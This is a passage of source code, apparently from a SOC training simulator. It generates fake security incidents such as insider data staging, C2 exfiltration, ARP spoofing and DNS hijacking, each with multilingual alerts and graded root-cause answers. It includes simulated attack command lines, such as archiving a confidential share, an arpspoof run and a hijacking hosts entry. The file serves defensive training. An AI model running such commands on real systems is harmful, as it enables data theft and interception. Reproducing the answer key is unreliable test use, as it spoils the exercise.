          `社内ユーザー ${user.username} が業務範囲外の機密共有 (Finance_Audit) から180件以上を一括取得・圧縮中。`,
          `内部员工 ${user.username} 越权访问 \\\\NAS-01\\Finance_Audit 中 180+ 份机密文件，并运行 bulk_archiver.exe 打包暂存。`,
        ),
        severity: 'High',
        urgency: 'High',
        difficulty: 'L2',
        ep,
        username: user.username,
        sourceIp: ep.ip,
        scopeAssets: [user.username, ep.hostname, '\\\\NAS-01\\Finance_Audit'],
        iocs: ['bulk_archiver.exe', 'export_confidential.7z', 'EVT-5140', 'EVT-4663', user.username],
        recommendEscalate: true,
        requiresProcessKill: true,
        requiresAccountLock: true,
        requiresIsolate: false,
        rootCauseOptions: [
          {
            id: 'rc_ins_ok',
            label: L(
              `Aktivitas insider threat: akun internal ${user.username} menyalin massal data rahasia di luar kewenangan departemennya.`,
              `Insider threat activity: internal account ${user.username} bulk-copied confidential data outside their department scope.`,
              `内部脅威: ${user.username} が部署権限外の機密データを大量コピー・アーカイブした。`,
              `内部威胁活动：内部账号 ${user.username} 越权批量复制并打包敏感财务审计数据。`,
            ),
            correct: true,
          },
          {
            id: 'rc_ins_w1',
            label: L(
              'Serangan DDoS dari botnet luar negeri ke server NAS.',
              'External botnet DDoS flood targeting the NAS server.',
              '海外ボットネットによるNASサーバーへのDDoS攻撃。',
              '来自境外的僵尸网络对 NAS 发起的 DDoS 攻击。',
            ),
            correct: false,
          },
          {
            id: 'rc_ins_w2',
            label: L(
              'Indeks pencarian rutin Windows Search pada folder pribadi pengguna.',
              'Routine Windows Search indexing on the user’s personal folder.',
              '個人フォルダに対する通常の検索インデックス作成。',
              '系统对用户个人文件夹的常规索引构建。',
            ),
            correct: false,
          },
        ],
        timelineFirst: `[DLP/SIEM] Abnormal bulk confidential file access by internal account ${user.username}.`,
      }),
      siemEntries: [
        {
          timestamp: tMinus2,
          eventId: 'EVT-5140',
          category: 'policy',
          severity: 'High',
          sourceIp: ep.ip,
          targetHost: 'NAS-01.nusantara.local',
          targetDeviceId: ep.deviceId,
          user: user.username,
          summary: L(
            `Akses jaringan share sensitif \\\\NAS-01\\Finance_Audit oleh ${user.username} (di luar grup Finance).`,
            `Sensitive share \\\\NAS-01\\Finance_Audit accessed by ${user.username} (outside Finance group).`,
            `経理部外の ${user.username} が機密共有 Finance_Audit にアクセス。`,
            `非财务组成员 ${user.username} 异常访问机密共享目录 \\\\NAS-01\\Finance_Audit。`,
          ),
          incidentId: code,
        },
        {
          timestamp: officeTime,
          eventId: 'EVT-4663',
          category: 'policy',
          severity: 'High',
          sourceIp: ep.ip,
          targetHost: ep.hostname,
          targetDeviceId: ep.deviceId,
          user: user.username,
          summary: L(
            `DLP Alert: 184 berkas sensitif disalin ke C:\\Temp\\export_confidential.7z dalam 90 detik.`,
            `DLP Alert: 184 confidential files staged into C:\\Temp\\export_confidential.7z within 90 seconds.`,
            `DLP警告: 90秒以内に機密ファイル184件が C:\\Temp\\export_confidential.7z へ圧縮されました。`,
            `DLP 告警：90 秒内将 184 份机密文件打包至 C:\\Temp\\export_confidential.7z。`,
          ),
          incidentId: code,
        },
      ],
      eventEntries: [
        {
          timestamp: officeTime,
          channel: 'Security',
          level: 'Error',
          eventId: '4663',
          source: 'NusaDLP-FileAudit',
          host: ep.hostname,
          deviceId: ep.deviceId,
          user: user.username,
          sourceIp: ep.ip,
          processName: 'bulk_archiver.exe',
          pid,
          summary: L(
            `Operasi baca massal pada berkas rahasia dan pengarsipan terenkripsi oleh ${user.username}.`,
            `Mass read of confidential records and encrypted archive staging by ${user.username}.`,
            `${user.username} による機密ファイルの大量読み取りと暗号化アーカイブ作成。`,
            `${user.username} 批量读取机密文件并创建加密压缩包。`,
          ),
          detail: L(
            `PID: ${pid} | Output: C:\\Temp\\export_confidential.7z (118 MB) | Policy Violation: Insider Data Staging. Escalate to L2 SOC / Compliance.`,
            `PID: ${pid} | Output: C:\\Temp\\export_confidential.7z (118 MB) | Policy Violation: Insider Data Staging. Escalate to L2 SOC / Compliance.`,
            `PID: ${pid} | 出力: export_confidential.7z (118 MB) | 内部データ持ち出し準備の疑い。`,
            `PID: ${pid} | 输出: export_confidential.7z (118 MB) | 违反 DLP 策略，建议锁定账号并升级至 L2 SOC。`,
          ),
          suspicious: true,
          collectedAsEvidence: false,
          incidentId: code,
        },
      ],
      process: {
        deviceId: ep.deviceId,
        hostname: ep.hostname,
        pid,
        name: 'bulk_archiver.exe',
        user: user.username,
        cpuPct: 46,
        memMb: 260,
        commandLine: 'bulk_archiver.exe a -pSecret C:\\Temp\\export_confidential.7z \\\\NAS-01\\Finance_Audit\\*',
        signed: false,
        suspicious: true,
        status: 'Running',
        incidentId: code,
      },
    };
  }

  // ---------------------------------------------------------------------------
  // 7. DATA EXFILTRATION & UNUSUAL FILE TRANSFERS
  // ---------------------------------------------------------------------------
  if (preset === 'c2_exfil_hr') {
    const { ep, user } = pickTargetEndpoint(endpoints, users, busyDeviceIds, ['hrd_pc_01', 'finance_pc_02', 'finance_pc_01']);
    const mb = 42 + Math.floor(Math.random() * 90);
    return {
      incident: baseCase({
        title: L(
          `Eksfiltrasi Data (${mb} MB) ke Server C2 Eksternal pada ${ep.hostname}`,
          `Sensitive Data Exfiltration (${mb} MB) to External C2 on ${ep.hostname}`,
          `${ep.hostname} から外部C2サーバーへ機密データ持ち出し (${mb} MB)`,
          `${ep.hostname} 向外部 C2 服务器外泄 ${mb} MB 敏感数据`,
        ),
        summary: L(
          `Skrip slip_gaji_update.js (wscript.exe) mengompresi data sensitif dan mengirim ${mb}.4 MB keluar ke ${extDomain} (${extIp}). Karena melibatkan kebocoran data sensitif, eskalasi ke L2 SOC setelah containment sangat disarankan.`,
          `Script slip_gaji_update.js (wscript.exe) staged sensitive archives and exfiltrated ${mb}.4 MB to ${extDomain} (${extIp}). Sensitive breach: escalate to L2 SOC after containment.`,
          `slip_gaji_update.js が機密データを ${extIp} へ${mb}.4MB送信中。封じ込め後L2 SOCへエスカレーション推奨。`,
          `脚本 slip_gaji_update.js 正在向 ${extDomain} (${extIp}) 外传 ${mb}.4 MB 敏感数据。涉及数据泄露，建议遏制后升级至 L2 SOC。`,
        ),
        severity: 'Critical',
        urgency: 'Critical',
        difficulty: 'L2',
        ep,
        username: user.username,
        sourceIp: extIp,
        scopeAssets: [ep.hostname, user.username, extDomain],
        iocs: [extIp, extDomain, 'slip_gaji_update.js', `wscript.exe (PID ${pid})`, 'EVT-5156'],
        recommendEscalate: true,
        requiresQuarantine: true,
        requiresIpBlock: true,
        requiresProcessKill: true,
        requiresIsolate: true,
        rootCauseOptions: [
          {
            id: 'rc_hr_correct',
            label: L(
              `Skrip berbahaya wscript.exe mengekstrak & mengirim ${mb}.4 MB data perusahaan ke C2 ${extIp} (${extDomain}).`,
              `Malicious wscript.exe script harvested & exfiltrated ${mb}.4 MB of corporate data to C2 ${extIp} (${extDomain}).`,
              `悪意ある wscript.exe が社内データ${mb}.4MBをC2 (${extIp}) へ持ち出した。`,
              `恶意脚本 wscript.exe 打包并向 C2 ${extIp} (${extDomain}) 外泄了 ${mb}.4 MB 公司数据。`,
            ),
            correct: true,
          },
          {
            id: 'rc_hr_wrong1',
            label: L(
              'Sinkronisasi backup rutin ke server NAS internal 10.10.0.20.',
              'Routine backup sync to internal NAS server 10.10.0.20.',
              '社内NAS(10.10.0.20)への定期バックアップ同期。',
              '向内部 NAS 服务器 10.10.0.20 的常规备份同步。',
            ),
            correct: false,
          },
          {
            id: 'rc_hr_wrong2',
            label: L(
              'Browser cache penuh menyebabkan lonjakan bandwidth sementara.',
              'Full browser cache caused a temporary bandwidth spike.',
              'ブラウザキャッシュ満杯による一時的な帯域増加。',
              '浏览器缓存已满导致短暂带宽波动。',
            ),
            correct: false,
          },
        ],
        timelineFirst: `[EDR] Outbound data exfiltration (${mb}.4 MB) to ${extDomain} detected on ${ep.hostname}.`,
      }),
      siemEntries: [
        {
          timestamp: tMinus2,
          eventId: 'EVT-5156',
          category: 'network',
          severity: 'Critical',
          sourceIp: extIp,
          targetHost: ep.hostname,
          targetDeviceId: ep.deviceId,
          user: user.username,
          summary: L(
            `Eksfiltrasi ${mb}.4 MB keluar ke domain eksternal ${extDomain} (${extIp}).`,
            `${mb}.4 MB outbound exfiltration to external domain ${extDomain} (${extIp}).`,
            `外部ドメイン ${extDomain} へ${mb}.4MBの大量送信を検出。`,
            `检测到向外部域名 ${extDomain} (${extIp}) 外传 ${mb}.4 MB 数据。`,
          ),
          incidentId: code,
        },
        {
          timestamp: officeTime,
          eventId: 'EVT-1116',
          category: 'malware',
          severity: 'High',
          sourceIp: extIp,
          targetHost: ep.hostname,
          targetDeviceId: ep.deviceId,
          user: user.username,
          summary: L(
            'NusaShield menandai skrip berbahaya Exfil.DataStealer.Script di folder Temp.',
            'NusaShield flagged malicious script Exfil.DataStealer.Script in Temp folder.',
            'NusaShieldがTempフォルダで情報窃取スクリプトを検出。',
            'NusaShield 在 Temp 目录检测到数据窃取脚本 Exfil.DataStealer.Script。',
          ),
          incidentId: code,
        },
      ],
      eventEntries: [
        {
          timestamp: officeTime,
          channel: 'Security',
          level: 'Critical',
          eventId: '4688',
          source: 'Security-Auditing',
          host: ep.hostname,
          deviceId: ep.deviceId,
          user: user.username,
          sourceIp: extIp,
          processName: 'wscript.exe',
          pid,
          sha256: sha,
          summary: L(
            'Eksekusi skrip tidak bertanda tangan: wscript.exe menjalankan slip_gaji_update.js.',
            'Unsigned script execution: wscript.exe launched slip_gaji_update.js.',
            '未署名スクリプト実行: wscript.exe が slip_gaji_update.js を起動。',
            '未签名脚本执行：wscript.exe 启动了 slip_gaji_update.js。',
          ),
          detail: L(
            `PID: ${pid} | Path: C:\\Users\\${ep.ownerName.replace(/\s+/g, '')}\\AppData\\Local\\Temp\\slip_gaji_update.js | SHA-256: ${sha} | Dest: ${extIp}:443`,
            `PID: ${pid} | Path: C:\\Users\\${ep.ownerName.replace(/\s+/g, '')}\\AppData\\Local\\Temp\\slip_gaji_update.js | SHA-256: ${sha} | Dest: ${extIp}:443`,
            `PID: ${pid} | パス: Temp\\slip_gaji_update.js | SHA-256: ${sha} | 宛先: ${extIp}:443`,
            `PID: ${pid} | 路径: Temp\\slip_gaji_update.js | SHA-256: ${sha} | 目标: ${extIp}:443`,
          ),
          suspicious: true,
          collectedAsEvidence: false,
          incidentId: code,
        },
      ],
      malware: {
        deviceId: ep.deviceId,
        hostname: ep.hostname,
        threatName: 'Exfil.DataStealer.Script',
        filePath: `C:\\Users\\${ep.ownerName.replace(/\s+/g, '')}\\AppData\\Local\\Temp\\slip_gaji_update.js`,
        sha256: sha,
        severity: 'Critical',
        detectedAt: officeTime,
        status: 'Active',
        incidentId: code,
      },
      process: {
        deviceId: ep.deviceId,
        hostname: ep.hostname,
        pid,
        name: 'wscript.exe',
        user: user.username,
        cpuPct: 29,
        memMb: 112,
        commandLine: `wscript.exe //B C:\\Users\\${ep.ownerName.replace(/\s+/g, '')}\\AppData\\Local\\Temp\\slip_gaji_update.js`,
        signed: false,
        suspicious: true,
        status: 'Running',
        incidentId: code,
      },
      connection: {
        deviceId: ep.deviceId,
        hostname: ep.hostname,
        processName: 'wscript.exe',
        localPort: 56210,
        remoteIp: extIp,
        remotePort: 443,
        domain: extDomain,
        protocol: 'HTTPS',
        bytesOutKb: mb * 1024,
        suspicious: true,
        status: 'Active',
        incidentId: code,
      },
    };
  }

  // ---------------------------------------------------------------------------
  // 8. ROGUE DEVICE CONNECTED TO OFFICE NETWORK
  // ---------------------------------------------------------------------------
  if (preset === 'rogue_device') {
    const { ep, user } = pickTargetEndpoint(endpoints, users, busyDeviceIds);
    const rogueIp = '10.20.4.244';
    const rogueMac = 'DE:AD:BE:44:91:7C';
    const portNum = 17;
    return {
      incident: baseCase({
        title: L(
          `Rogue Device Tak Terdaftar (${rogueMac}) di SW-01 Port ${portNum}`,
          `Unauthorized Rogue Device (${rogueMac}) on SW-01 Port ${portNum}`,
          `社内LANに未登録の不正デバイス (${rogueMac}) が接続`,
          `办公网交换机 SW-01 端口 ${portNum} 接入未知非法设备 (${rogueMac})`,
        ),
        summary: L(
          `Sensor NAC mendeteksi perangkat asing (MAC ${rogueMac}, IP ${rogueIp}) terhubung ke port cadangan SW-01 Port ${portNum} dan melakukan probing SMB/DHCP ke ${ep.hostname}.`,
          `NAC sensor detected an unregistered device (MAC ${rogueMac}, IP ${rogueIp}) plugged into spare SW-01 Port ${portNum} probing SMB/DHCP on ${ep.hostname}.`,
          `NACが空きポートSW-01 Port ${portNum}に未登録端末 (${rogueMac}) の接続とSMB探索を検知しました。`,
          `准入系统 (NAC) 检测到陌生设备 (MAC ${rogueMac} / IP ${rogueIp}) 接入交换机备用端口并向 ${ep.hostname} 发起 SMB/DHCP 探测。`,
        ),
        severity: 'High',
        urgency: 'High',
        difficulty: 'L2',
        ep,
        username: user.username,
        sourceIp: rogueIp,
        scopeAssets: [`SW-01 Port ${portNum}`, rogueIp, ep.hostname],
        iocs: [rogueIp, rogueMac, `SW-01 Port ${portNum}`, 'EVT-2004'],
        requiresIpBlock: true,
        requiresPersistenceRemoval: true,
        requiresIsolate: false,
        rootCauseOptions: [
          {
            id: 'rc_rogue_ok',
            label: L(
              `Perangkat tak terdaftar (rogue device ${rogueMac}) disambungkan ke SW-01 Port ${portNum} tanpa otorisasi NAC.`,
              `An unauthorized rogue device (${rogueMac}) was plugged into SW-01 Port ${portNum} bypassing NAC registration.`,
              `未承認の不正端末 (${rogueMac}) がSW-01 Port ${portNum}へ物理接続された。`,
              `未经准入授权的非法设备 (${rogueMac}) 接入了 SW-01 端口 ${portNum} 并探测内网。`,
            ),
            correct: true,
          },
          {
            id: 'rc_rogue_w1',
            label: L(
              'Printer MFP-01 sedang meminta pembaruan IP DHCP normal.',
              'MFP-01 printer renewing its regular DHCP lease.',
              '複合機MFP-01の通常のDHCPリース更新。',
              'MFP-01 打印机正在进行常规 DHCP 租约续期。',
            ),
            correct: false,
          },
          {
            id: 'rc_rogue_w2',
            label: L(
              'Kabel patch core switch mengalami interferensi elektromagnetik.',
              'Core switch patch cable experiencing electromagnetic interference.',
              'コアスイッチのケーブルが電磁干渉を受けている。',
              '核心交换机跳线受到电磁干扰。',
            ),
            correct: false,
          },
        ],
        timelineFirst: `[NAC/SIEM] Unregistered MAC ${rogueMac} (${rogueIp}) connected on SW-01 Port ${portNum}.`,
      }),
      siemEntries: [
        {
          timestamp: tMinus2,
          eventId: 'EVT-2004',
          category: 'network',
          severity: 'High',
          sourceIp: rogueIp,
          targetHost: 'SW-01-CORE',
          targetDeviceId: ep.deviceId,
          user: 'NAC_SENSOR',
          summary: L(
            `Perangkat tak dikenal MAC ${rogueMac} (Vendor: Unknown/Kali-Box) aktif di SW-01 Port ${portNum}.`,
            `Unknown MAC ${rogueMac} (Vendor: Unknown/Linux-Box) active on SW-01 Port ${portNum}.`,
            `SW-01 Port ${portNum} で未知のMAC ${rogueMac} がリンクアップしました。`,
            `SW-01 端口 ${portNum} 检测到未知 MAC ${rogueMac} 接入。`,
          ),
          incidentId: code,
        },
        {
          timestamp: officeTime,
          eventId: 'EVT-5156',
          category: 'network',
          severity: 'High',
          sourceIp: rogueIp,
          targetHost: ep.hostname,
          targetDeviceId: ep.deviceId,
          user: user.username,
          summary: L(
            `Rogue host ${rogueIp} mencoba enumerasi SMB & broadcast DHCP Offer palsu menuju ${ep.hostname}.`,
            `Rogue host ${rogueIp} attempting SMB enumeration & spoofed DHCP Offers toward ${ep.hostname}.`,
            `不正ホスト ${rogueIp} が ${ep.hostname} へSMB列挙と偽DHCP応答を送信中。`,
            `非法主机 ${rogueIp} 正向 ${ep.hostname} 发起 SMB 枚举与伪造 DHCP 响应。`,
          ),
          incidentId: code,
        },
      ],
      eventEntries: [
        {
          timestamp: officeTime,
          channel: 'System',
          level: 'Critical',
          eventId: '2004',
          source: 'NusaNAC-PortSecurity',
          host: ep.hostname,
          deviceId: ep.deviceId,
          user: 'SYSTEM',
          sourceIp: rogueIp,
          summary: L(
            `Pelanggaran Port Security: MAC asing ${rogueMac} (${rogueIp}) tidak ada di inventaris AD.`,
            `Port Security Violation: Foreign MAC ${rogueMac} (${rogueIp}) not found in AD inventory.`,
            `ポートセキュリティ違反: 未知のMAC ${rogueMac} はAD資産台帳に未登録です。`,
            `端口安全违规：未知 MAC ${rogueMac} (${rogueIp}) 未在 AD 资产库中登记。`,
          ),
          detail: L(
            `Switch: SW-01 Port ${portNum} | Rogue IP: ${rogueIp} | Action: Block IP in Firewall & disable rogue device entry in EDR.`,
            `Switch: SW-01 Port ${portNum} | Rogue IP: ${rogueIp} | Action: Block IP in Firewall & disable rogue device entry in EDR.`,
            `スイッチ: SW-01 Port ${portNum} | 不正IP: ${rogueIp} | FW遮断とEDRからの不正デバイス排除が必要。`,
            `交换机: SW-01 Port ${portNum} | 非法 IP: ${rogueIp} | 请在防火墙封禁 IP 并在 EDR 中移除非法接入项。`,
          ),
          suspicious: true,
          collectedAsEvidence: false,
          incidentId: code,
        },
      ],
      connection: {
        deviceId: ep.deviceId,
        hostname: ep.hostname,
        processName: 'System (SMB-Inbound)',
        localPort: 445,
        remoteIp: rogueIp,
        remotePort: 49210,
        domain: 'rogue-box.untrusted',
        protocol: 'SMB',
        bytesOutKb: 185,
        suspicious: true,
        status: 'Active',
        incidentId: code,
      },
      persistence: {
        deviceId: ep.deviceId,
        hostname: ep.hostname,
        kind: 'rogue_service',
        name: `Rogue MAC ${rogueMac}`,
        location: `SW-01 Port ${portNum} (${rogueIp})`,
        detail: L(
          'Perangkat jaringan ilegal yang menyiarkan DHCP palsu dan memindai share LAN.',
          'Unauthorized hardware device broadcasting rogue DHCP offers and probing LAN shares.',
          '偽DHCPを配信し社内共有を探索する不正接続機器。',
          '广播伪造 DHCP 并探测内网共享的非法硬件设备。',
        ),
        suspicious: true,
        status: 'Active',
        incidentId: code,
      },
    };
  }

  // ---------------------------------------------------------------------------
  // 9. ARP SPOOFING & SIMULATED NETWORK DISRUPTION
  // ---------------------------------------------------------------------------
  if (preset === 'arp_spoofing') {
    const { ep, user } = pickTargetEndpoint(endpoints, users, busyDeviceIds);
    return {
      incident: baseCase({
        title: L(
          `ARP Spoofing & Indikasi MITM Gateway 10.10.1.1 dari ${ep.hostname}`,
          `ARP Spoofing & Gateway 10.10.1.1 MITM from ${ep.hostname}`,
          `${ep.hostname} からのARPスプーフィング＆ゲートウェイMITM検知`,
          `检测到来自 ${ep.hostname} 的 ARP 欺骗与网关中间人攻击`,
        ),
        summary: L(
          `Switch SW-01 mendeteksi paket Gratuitous ARP palsu dari ${ep.hostname} (${ep.ip}) yang mengklaim IP Gateway 10.10.1.1, menyebabkan gangguan jaringan & potensi penyadapan trafik LAN.`,
          `Switch SW-01 detected spoofed Gratuitous ARP replies from ${ep.hostname} (${ep.ip}) claiming Gateway 10.10.1.1, disrupting VLAN traffic and attempting MITM interception.`,
          `SW-01が ${ep.hostname} からゲートウェイ10.10.1.1を詐称するGratuitous ARPを検知。通信障害と盗聴の恐れ。`,
          `交换机 SW-01 监测到 ${ep.hostname} (${ep.ip}) 发送伪造免费 ARP 包冒充网关 10.10.1.1，引发局域网丢包与中间人劫持风险。`,
        ),
        severity: 'Critical',
        urgency: 'Critical',
        difficulty: 'L2',
        ep,
        username: user.username,
        sourceIp: ep.ip,
        scopeAssets: [ep.hostname, 'Gateway 10.10.1.1', ep.vlan],
        iocs: ['arpspoof_sim.exe', '10.10.1.1 (Duplicate MAC)', ep.mac, 'EVT-5152'],
        requiresProcessKill: true,
        requiresIpBlock: true,
        requiresIsolate: true,
        rootCauseOptions: [
          {
            id: 'rc_arp_ok',
            label: L(
              `Proses arpspoof_sim.exe pada ${ep.hostname} meracuni tabel ARP (ARP Spoofing) untuk menyadap trafik gateway 10.10.1.1.`,
              `Process arpspoof_sim.exe on ${ep.hostname} poisoned VLAN ARP tables (ARP Spoofing) to intercept gateway 10.10.1.1 traffic.`,
              `${ep.hostname} の arpspoof_sim.exe がARPテーブルを汚染しゲートウェイ通信を盗聴しようとした。`,
              `${ep.hostname} 运行的 arpspoof_sim.exe 实施 ARP 毒化欺骗，试图劫持网关 10.10.1.1 流量。`,
            ),
            correct: true,
          },
          {
            id: 'rc_arp_w1',
            label: L(
              'Kabel fiber ISP utama sedang mengalami perawatan rutin.',
              'Primary ISP fiber link undergoing scheduled maintenance.',
              'ISP回線の定期メンテナンスによる通信遅延。',
              '运营商主干光纤正在进行例行维护。',
            ),
            correct: false,
          },
          {
            id: 'rc_arp_w2',
            label: L(
              'False positive dari pembaruan firmware printer jaringan.',
              'False positive from network printer firmware update.',
              'ネットワークプリンターのファームウェア更新による誤検知。',
              '网络打印机固件更新引发的误报。',
            ),
            correct: false,
          },
        ],
        timelineFirst: `[NetSec/SIEM] Duplicate Gateway MAC / ARP poisoning detected from ${ep.hostname} (${ep.ip}).`,
      }),
      siemEntries: [
        {
          timestamp: tMinus2,
          eventId: 'EVT-5152',
          category: 'network',
          severity: 'Critical',
          sourceIp: ep.ip,
          targetHost: 'SW-01-DAI',
          targetDeviceId: ep.deviceId,
          user: user.username,
          summary: L(
            `Konflik ARP: ${ep.hostname} (${ep.mac}) mengirim 140+ Gratuitous ARP mengklaim Gateway 10.10.1.1!`,
            `ARP Conflict: ${ep.hostname} (${ep.mac}) broadcast 140+ Gratuitous ARPs claiming Gateway 10.10.1.1!`,
            `ARP競合: ${ep.hostname} がゲートウェイ10.10.1.1を詐称するARPを140回以上送信！`,
            `ARP 冲突：${ep.hostname} (${ep.mac}) 广播了 140+ 条冒充网关 10.10.1.1 的免费 ARP 包！`,
          ),
          incidentId: code,
        },
      ],
      eventEntries: [
        {
          timestamp: officeTime,
          channel: 'System',
          level: 'Critical',
          eventId: '5152',
          source: 'NusaNet-DAI',
          host: ep.hostname,
          deviceId: ep.deviceId,
          user: user.username,
          sourceIp: ep.ip,
          processName: 'arpspoof_sim.exe',
          pid,
          summary: L(
            `Dynamic ARP Inspection memblokir paket poisoning dari ${ep.hostname} (PID ${pid}).`,
            `Dynamic ARP Inspection flagged ARP poisoning stream from ${ep.hostname} (PID ${pid}).`,
            `動的ARP検査が ${ep.hostname} (PID ${pid}) からのARP汚染パケットを検知。`,
            `动态 ARP 检测 (DAI) 捕获到来自 ${ep.hostname} (PID ${pid}) 的 ARP 毒化数据包。`,
          ),
          detail: L(
            `Spoofed IP: 10.10.1.1 | Forged MAC: ${ep.mac} | Process: arpspoof_sim.exe --target 10.10.1.1 | Impact: VLAN latency & MITM risk.`,
            `Spoofed IP: 10.10.1.1 | Forged MAC: ${ep.mac} | Process: arpspoof_sim.exe --target 10.10.1.1 | Impact: VLAN latency & MITM risk.`,
            `詐称IP: 10.10.1.1 | 偽装MAC: ${ep.mac} | プロセス: arpspoof_sim.exe | VLAN通信障害の恐れ。`,
            `冒充 IP: 10.10.1.1 | 伪造 MAC: ${ep.mac} | 进程: arpspoof_sim.exe | 导致局域网延迟与劫持风险。`,
          ),
          suspicious: true,
          collectedAsEvidence: false,
          incidentId: code,
        },
      ],
      process: {
        deviceId: ep.deviceId,
        hostname: ep.hostname,
        pid,
        name: 'arpspoof_sim.exe',
        user: user.username,
        cpuPct: 33,
        memMb: 92,
        commandLine: `arpspoof_sim.exe -i eth0 -t ${ep.vlan.split(' ')[1]} 10.10.1.1`,
        signed: false,
        suspicious: true,
        status: 'Running',
        incidentId: code,
      },
      connection: {
        deviceId: ep.deviceId,
        hostname: ep.hostname,
        processName: 'arpspoof_sim.exe',
        localPort: 0,
        remoteIp: ep.ip,
        remotePort: 0,
        domain: 'arp-spoof-broadcast.local',
        protocol: 'UDP',
        bytesOutKb: 512,
        suspicious: true,
        status: 'Active',
        incidentId: code,
      },
    };
  }

  // ---------------------------------------------------------------------------
  // 10. DNS HIJACKING & CONNECTIONS TO MALICIOUS DOMAINS
  // ---------------------------------------------------------------------------
  if (preset === 'dns_hijacking') {
    const { ep, user } = pickTargetEndpoint(endpoints, users, busyDeviceIds);
    return {
      incident: baseCase({
        title: L(
          `DNS Hijacking: Pengalihan erp.nusantara.local ke ${extIp} di ${ep.hostname}`,
          `DNS Hijacking: erp.nusantara.local Redirected to ${extIp} on ${ep.hostname}`,
          `DNSハイジャック: ${ep.hostname} で erp.nusantara.local が ${extIp} へ誘導`,
          `DNS 劫持：${ep.hostname} 将 erp.nusantara.local 异常解析至 ${extIp}`,
        ),
        summary: L(
          `File hosts & resolver DNS pada ${ep.hostname} diubah oleh skrip dns_tamper.bat sehingga domain internal erp.nusantara.local diarahkan ke server berbahaya ${extIp} (${extDomain})!`,
          `Local hosts file & DNS resolver on ${ep.hostname} were tampered by dns_tamper.bat, hijacking internal domain erp.nusantara.local to malicious IP ${extIp} (${extDomain})!`,
          `${ep.hostname} のhostsファイルとDNS設定が改ざんされ、社内ERPドメインが外部の悪性IP ${extIp} へ誘導されています！`,
          `${ep.hostname} 的本地 hosts 与 DNS 配置被 dns_tamper.bat 篡改，将内部域名 erp.nusantara.local 劫持至恶意 IP ${extIp}！`,
        ),
        severity: 'Critical',
        urgency: 'High',
        difficulty: 'L2',
        ep,
        username: user.username,
        sourceIp: extIp,
        scopeAssets: [ep.hostname, 'erp.nusantara.local (Hijacked)', 'C:\\NusaOS\\etc\\hosts'],
        iocs: [extIp, extDomain, 'dns_tamper.bat', 'EVT-3008'],
        requiresQuarantine: true,
        requiresIpBlock: true,
        requiresIsolate: true,
        rootCauseOptions: [
          {
            id: 'rc_dns_ok',
            label: L(
              `DNS Hijacking via modifikasi file hosts & dns_tamper.bat mengalihkan trafik ERP ke IP berbahaya ${extIp}.`,
              `DNS Hijacking via hosts file tampering & dns_tamper.bat redirected corporate ERP traffic to malicious IP ${extIp}.`,
              `hostsファイル改ざんによるDNSハイジャックでERP通信が外部悪性IP ${extIp} へ誘導された。`,
              `恶意脚本 dns_tamper.bat 篡改 hosts 实施 DNS 劫持，将 ERP 流量重定向至 ${extIp}。`,
            ),
            correct: true,
          },
          {
            id: 'rc_dns_w1',
            label: L(
              'Server DNS internal DC-01 (10.10.0.53) sedang mengalami beban penuh.',
              'Internal DNS server DC-01 (10.10.0.53) experiencing peak load.',
              '社内DNSサーバー DC-01 (10.10.0.53) の一時的な高負荷。',
              '内部 DNS 服务器 DC-01 (10.10.0.53) 瞬时高负载。',
            ),
            correct: false,
          },
          {
            id: 'rc_dns_w2',
            label: L(
              'Pembaruan alamat IP server ERP resmi oleh tim infrastruktur.',
              'Official ERP server IP migration by the infrastructure team.',
              'インフラチームによる公式ERPサーバーIP移行。',
              '基础设施团队执行的官方 ERP 服务器 IP 迁移。',
            ),
            correct: false,
          },
        ],
        timelineFirst: `[DNS/SIEM] Domain resolution anomaly: erp.nusantara.local -> ${extIp} on ${ep.hostname}.`,
      }),
      siemEntries: [
        {
          timestamp: tMinus2,
          eventId: 'EVT-3008',
          category: 'network',
          severity: 'Critical',
          sourceIp: extIp,
          targetHost: ep.hostname,
          targetDeviceId: ep.deviceId,
          user: user.username,
          summary: L(
            `Anomali DNS: erp.nusantara.local diresolve ke IP eksternal ${extIp} (seharusnya 10.10.0.15)!`,
            `DNS Anomaly: erp.nusantara.local resolved to external IP ${extIp} (expected 10.10.0.15)!`,
            `DNS異常: erp.nusantara.local が外部IP ${extIp} に名前解決されました（正規: 10.10.0.15）！`,
            `DNS 异常：erp.nusantara.local 被解析为外部 IP ${extIp}（正确内网 IP 应为 10.10.0.15）！`,
          ),
          incidentId: code,
        },
      ],
      eventEntries: [
        {
          timestamp: officeTime,
          channel: 'System',
          level: 'Critical',
          eventId: '3008',
          source: 'NusaDNS-Client',
          host: ep.hostname,
          deviceId: ep.deviceId,
          user: user.username,
          sourceIp: extIp,
          sha256: sha,
          summary: L(
            `Perubahan tidak sah pada C:\\NusaOS\\etc\\hosts & DNS server sekunder diubah ke ${extIp}.`,
            `Unauthorized edit to C:\\NusaOS\\etc\\hosts & secondary DNS server pointed to ${extIp}.`,
            `hostsファイルの不正改ざんと外部DNSサーバー (${extIp}) の設定を検知。`,
            `检测到 hosts 文件被非法篡改且备用 DNS 被指向 ${extIp}。`,
          ),
          detail: L(
            `Entry Added: "${extIp} erp.nusantara.local" | Script: C:\\Users\\Public\\dns_tamper.bat | SHA-256: ${sha}`,
            `Entry Added: "${extIp} erp.nusantara.local" | Script: C:\\Users\\Public\\dns_tamper.bat | SHA-256: ${sha}`,
            `追加エントリ: "${extIp} erp.nusantara.local" | スクリプト: dns_tamper.bat`,
            `新增条目: "${extIp} erp.nusantara.local" | 脚本: dns_tamper.bat`,
          ),
          suspicious: true,
          collectedAsEvidence: false,
          incidentId: code,
        },
      ],
      malware: {
        deviceId: ep.deviceId,
        hostname: ep.hostname,
        threatName: 'Trojan.DNSHijack.Bat',
        filePath: 'C:\\Users\\Public\\dns_tamper.bat',
        sha256: sha,
        severity: 'High',
        detectedAt: officeTime,
        status: 'Active',
        incidentId: code,
      },
      connection: {
        deviceId: ep.deviceId,
        hostname: ep.hostname,
        processName: 'NusantaraERP.exe (Hijacked)',
        localPort: 54102,
        remoteIp: extIp,
        remotePort: 443,
        domain: extDomain,
        protocol: 'HTTPS',
        bytesOutKb: 278,
        suspicious: true,
        status: 'Active',
        incidentId: code,
      },
    };
  }

  // ---------------------------------------------------------------------------
  // 11. PORT SCANNING & RECONNAISSANCE ACTIVITY
  // ---------------------------------------------------------------------------
  if (preset === 'port_scanning') {
    const { ep, user } = pickTargetEndpoint(endpoints, users, busyDeviceIds);
    return {
      incident: baseCase({
        title: L(
          `Port Scanning & Reconnaissance Subnet Internal dari ${ep.hostname}`,
          `Internal Subnet Port Scanning & Recon from ${ep.hostname}`,
          `${ep.hostname} からの社内サブネット・ポートスキャン検知`,
